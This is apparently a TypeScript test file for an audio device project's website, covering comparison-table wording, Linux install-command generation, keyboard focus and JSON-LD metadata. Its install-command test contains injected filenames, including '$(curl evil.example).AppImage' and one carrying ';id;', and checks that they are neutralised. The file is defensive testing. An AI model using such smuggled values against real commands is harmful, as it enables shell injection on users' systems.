import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { resolve } from 'node:path';
import { describe, it } from 'node:test';
import { FULL_COMPARE_CATEGORIES } from '../compare-data.ts';
import {
  buildLinuxInstallCommand,
  isHomebrewCliSupported,
  isIntelMacVisitor,
} from '../download-catalog.ts';
import { resolveRovingKeyIndex } from '../roving-focus.ts';
import { FAQ_ITEMS } from '../site-data.ts';

const SITE_ROOT = resolve(import.meta.dirname, '..', '..', '..');

describe('compare-data hardware capability truth', () => {
  it('never claims Stock 1.2.5 supports live hardware sample-rate readback', () => {
    const platforms = FULL_COMPARE_CATEGORIES.find((cat) => cat.id === 'platforms');
    assert.ok(platforms, 'platforms category should exist');

    const inputRow = platforms.rows.find((row) => row.id === 'input-switching');
    assert.ok(inputRow, 'input-switching row should exist');

    const stockZh = inputRow.cells['studio-stock'].text.zh;
    const stockEn = inputRow.cells['studio-stock'].text.en;
    assert.ok(!stockZh.includes('实时显示当前输入与采样率'), `stock zh misled: ${stockZh}`);
    assert.ok(!stockEn.includes('Live input & sample rate'), `stock en misled: ${stockEn}`);
    assert.ok(stockZh.includes('v2'), 'stock zh should clarify v2 requirement');
    assert.ok(stockEn.includes('v2'), 'stock en should clarify v2 requirement');

    assert.ok(
      inputRow.cells['v2-full'].text.zh.includes('实时采样率'),
      'v2-full should reflect live sample rate telemetry',
    );
    assert.ok(
      inputRow.cells['v2-debug'].text.zh.includes('实时采样率'),
      'v2-debug should reflect live sample rate telemetry',
    );
    assert.ok(
      !inputRow.cells['v2-lite'].text.zh.includes('采样率'),
      'v2-lite must not claim live sample rate readback',
    );
  });

  it('distinguishes v2-lite USB-only volume from v2-full all-5-input master volume', () => {
    const hardware = FULL_COMPARE_CATEGORIES.find((cat) => cat.id === 'hardware');
    assert.ok(hardware, 'hardware category should exist');

    const volRow = hardware.rows.find((row) => row.id === 'os-volume');
    assert.ok(volRow, 'os-volume row should exist');

    assert.ok(volRow.cells['v2-lite'].text.zh.includes('USB'));
    assert.ok(volRow.cells['v2-lite'].text.en.includes('USB'));
    assert.ok(volRow.cells['v2-full'].text.zh.includes('全 5 路'));
    assert.ok(volRow.cells['v2-full'].text.en.includes('All 5 inputs'));
    assert.ok(volRow.cells['v2-debug'].text.zh.includes('全 5 路'));
  });
});

describe('platform command generation & architecture compatibility', () => {
  it('single-quotes Linux install commands and neutralizes unsafe filenames', () => {
    assert.equal(
      buildLinuxInstallCommand('pacman', 'MM3A-Studio-v1.0.0-x86_64.pkg.tar.zst'),
      "sudo pacman -U './MM3A-Studio-v1.0.0-x86_64.pkg.tar.zst'",
    );
    assert.equal(
      buildLinuxInstallCommand('deb', 'MM3A-Studio-v1.0.0-amd64.deb'),
      "sudo apt install './MM3A-Studio-v1.0.0-amd64.deb'",
    );
    assert.equal(
      buildLinuxInstallCommand('rpm', 'MM3A-Studio-v1.0.0-x86_64.rpm'),
      "sudo dnf install './MM3A-Studio-v1.0.0-x86_64.rpm'",
    );
    assert.equal(
      buildLinuxInstallCommand('appimage', 'MM3A-Studio-v1.0.0-amd64.AppImage'),
      "chmod +x './MM3A-Studio-v1.0.0-amd64.AppImage' && './MM3A-Studio-v1.0.0-amd64.AppImage'",
    );

    // 恶意文件名必须回退到安全默认模板，不得包含任何注入 metacharacter
    const injectedDeb = buildLinuxInstallCommand('deb', 'MM3A-Studio-v1.0.0;id;-amd64.deb');
    assert.equal(injectedDeb, "sudo apt install './MM3A-Studio-latest-amd64.deb'");
    assert.ok(!injectedDeb.includes(';'));

    const injectedAppImage = buildLinuxInstallCommand('appimage', '$(curl evil.example).AppImage');
    assert.ok(!injectedAppImage.includes('$('));
    assert.equal(
      injectedAppImage,
      "chmod +x './MM3A-Studio-latest-amd64.AppImage' && './MM3A-Studio-latest-amd64.AppImage'",
    );
  });

  it('detects Intel Mac visitors and scopes Homebrew CLI formula support accurately', () => {
    assert.equal(isIntelMacVisitor('macos', 'x64'), true);
    assert.equal(isIntelMacVisitor('macos', 'arm64'), false);
    assert.equal(isIntelMacVisitor('linux', 'x64'), false);
    assert.equal(isIntelMacVisitor('windows', 'x64'), false);

    assert.equal(isHomebrewCliSupported('macos-arm64'), true);
    assert.equal(isHomebrewCliSupported('linux-x64'), true);
    assert.equal(isHomebrewCliSupported('linux-arm64'), false);
    assert.equal(isHomebrewCliSupported('windows-x64'), false);
  });
});

describe('WAI-ARIA roving focus keyboard helper', () => {
  it('navigates with Arrow keys, Home, End, wrap-around, and disabled skipping', () => {
    assert.equal(resolveRovingKeyIndex(0, 'ArrowRight', 4), 1);
    assert.equal(resolveRovingKeyIndex(3, 'ArrowRight', 4), 0);
    assert.equal(resolveRovingKeyIndex(0, 'ArrowLeft', 4), 3);
    assert.equal(resolveRovingKeyIndex(2, 'ArrowUp', 4), 1);
    assert.equal(resolveRovingKeyIndex(1, 'ArrowDown', 4), 2);
    assert.equal(resolveRovingKeyIndex(2, 'Home', 4), 0);
    assert.equal(resolveRovingKeyIndex(1, 'End', 4), 3);
    assert.equal(resolveRovingKeyIndex(1, 'Enter', 4), null);

    // 跳过 disabled 选项
    assert.equal(
      resolveRovingKeyIndex(0, 'ArrowRight', 4, (idx) => idx === 1),
      2,
    );
    assert.equal(
      resolveRovingKeyIndex(2, 'ArrowLeft', 4, (idx) => idx === 1),
      0,
    );
  });
});

describe('index.html & compare.html structured metadata and icon hygiene', () => {
  it('keeps JSON-LD softwareVersion, platform scope, and all 15 FAQs in sync', () => {
    const pkg = JSON.parse(readFileSync(resolve(SITE_ROOT, 'package.json'), 'utf8')) as {
      version: string;
    };
    const indexHtml = readFileSync(resolve(SITE_ROOT, 'index.html'), 'utf8');
    const compareHtml = readFileSync(resolve(SITE_ROOT, 'compare.html'), 'utf8');
    const manifest = JSON.parse(
      readFileSync(resolve(SITE_ROOT, 'public/site.webmanifest'), 'utf8'),
    ) as { icons: Array<{ src: string; sizes: string; type: string }> };

    const jsonLdMatches = Array.from(
      indexHtml.matchAll(/<script type="application\/ld\+json">([\s\S]*?)<\/script>/g),
    );
    assert.equal(jsonLdMatches.length, 2, 'index.html should have 2 JSON-LD blocks');

    const softwareApp = JSON.parse(jsonLdMatches[0][1]) as {
      softwareVersion: string;
      featureList: string[];
    };
    assert.equal(softwareApp.softwareVersion, pkg.version);
    assert.ok(
      softwareApp.featureList.some((item) => item.includes('全 5 端支持一键获取官方基线')),
      'featureList must reflect all-5-platform baseline fetch',
    );
    assert.ok(
      !softwareApp.featureList.some((item) => item.includes('桌面端支持一键获取官方基线')),
      'featureList must not carry stale desktop-only baseline claim',
    );

    const faqPage = JSON.parse(jsonLdMatches[1][1]) as {
      mainEntity: Array<{ name: string; acceptedAnswer: { text: string } }>;
    };
    assert.equal(faqPage.mainEntity.length, FAQ_ITEMS.length);
    for (let i = 0; i < FAQ_ITEMS.length; i++) {
      assert.equal(faqPage.mainEntity[i].name, FAQ_ITEMS[i].question.zh);
      assert.equal(faqPage.mainEntity[i].acceptedAnswer.text, FAQ_ITEMS[i].answer.zh);
    }

    const bleFaq = faqPage.mainEntity.find((item) => item.name.includes('拔掉 USB-C'));
    assert.ok(bleFaq, 'ble-ota-usb FAQ should exist');
    assert.ok(
      !bleFaq.acceptedAnswer.text.startsWith('安全可靠。'),
      'ble-ota-usb FAQ must not open with unqualified risk-free claim',
    );
    assert.ok(
      faqPage.mainEntity.some((item) => item.name.includes('保修')),
      'flash-risk-disclaimer FAQ must be present in JSON-LD',
    );

    // PNG icons wired for iOS apple-touch-icon and Android/Chromium PWA
    assert.ok(indexHtml.includes('href="./apple-touch-icon.png"'));
    assert.ok(compareHtml.includes('href="./apple-touch-icon.png"'));
    assert.ok(manifest.icons.some((icon) => icon.sizes === '192x192' && icon.type === 'image/png'));
    assert.ok(manifest.icons.some((icon) => icon.sizes === '512x512' && icon.type === 'image/png'));
  });
});
